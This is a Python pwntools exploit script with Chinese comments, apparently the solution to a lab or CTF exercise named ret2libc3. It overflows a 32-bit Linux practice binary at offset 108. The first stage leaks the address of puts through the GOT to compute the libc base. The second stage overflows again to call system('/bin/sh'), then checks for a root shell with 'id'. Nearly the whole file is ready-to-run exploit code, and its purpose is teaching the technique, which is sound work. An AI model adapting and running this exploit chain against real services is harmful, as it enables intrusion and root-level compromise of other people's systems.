#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2libc3 —— 实验 2A 第 6 题（顶点）
目标：二进制里既没有 system，也没有 "/bin/sh"。
      第一步 puts(puts@got) 把 puts 的真实地址打印出来 -> 算出 libc 基址
      第二步 回到 main 再打一次溢出 -> system("/bin/sh")
运行：python3 ret2libc3.py [-i]
"""
import os
import sys
from pwn import *

HERE = os.path.dirname(os.path.abspath(__file__))
TARGET = os.path.normpath(os.path.join(HERE, '..', 'targets', 'ret2libc3'))

context(log_level='info', arch='i386', os='linux')
elf = ELF(TARGET, checksec=False)

OFFSET = 108

# 本机的 32 位 glibc（题目环境自带的 libc，等价于"盗取靶机 libc.so"）
LIBC_CANDIDATES = ['/usr/lib32/libc.so.6', '/lib/i386-linux-gnu/libc.so.6', '/lib32/libc.so.6']

def load_libc():
    for path in LIBC_CANDIDATES:
        if os.path.exists(path):
            return ELF(path, checksec=False)
    raise SystemExit('找不到 32 位 libc，请安装 libc6:i386')

def main():
    libc = load_libc()
    puts_plt = elf.plt['puts']
    puts_got = elf.got['puts']
    main_addr = elf.symbols['main']

    log.info('puts@plt = %#x   puts@got = %#x   main = %#x',
             puts_plt, puts_got, main_addr)
    log.info('libc: puts=%#x  system=%#x', libc.symbols['puts'], libc.symbols['system'])

    p = process(TARGET)
    p.recvuntil(b'challenge!\n')

    # ---------- 第一枪：泄漏 puts 的真实地址 ----------
    # 布局：[108 填充][puts@plt][返回到 main][参数 = puts@got]
    stage1 = flat(b'A' * OFFSET, puts_plt, main_addr, puts_got)
    p.sendline(stage1)

    leak = u32(p.recvn(4))          # puts 打印出来的是 4 字节地址
    p.recvline()                    # 吃掉 puts 补的换行
    libc_base = leak - libc.symbols['puts']
    log.success('泄漏 puts = %#x  ->  libc base = %#x', leak, libc_base)

    # ---------- 第二枪：算 system / "/bin/sh"，再溢出一次 ----------
    system = libc_base + libc.symbols['system']
    binsh  = libc_base + next(libc.search(b'/bin/sh'))
    log.info('system = %#x   "/bin/sh" = %#x', system, binsh)

    p.recvuntil(b'challenge!\n')    # 程序回到 main，重新打印欢迎语
    stage2 = flat(b'A' * OFFSET, system, 0xdeadbeef, binsh)
    p.sendline(stage2)

    if '-i' in sys.argv:
        p.interactive()
        return

    sleep(0.3)   # 等 shell 起来：gets 会预读 stdin，立刻发命令可能被吞掉
    p.sendline(b'echo PWNED_ret2libc3; id; echo DONE_ret2libc3')
    out = p.recvuntil(b'DONE_ret2libc3', timeout=5)
    print(out.decode('utf-8', 'replace').strip())
    assert b'uid=0' in out
    log.success('ret2libc3 利用成功')

if __name__ == '__main__':
    main()
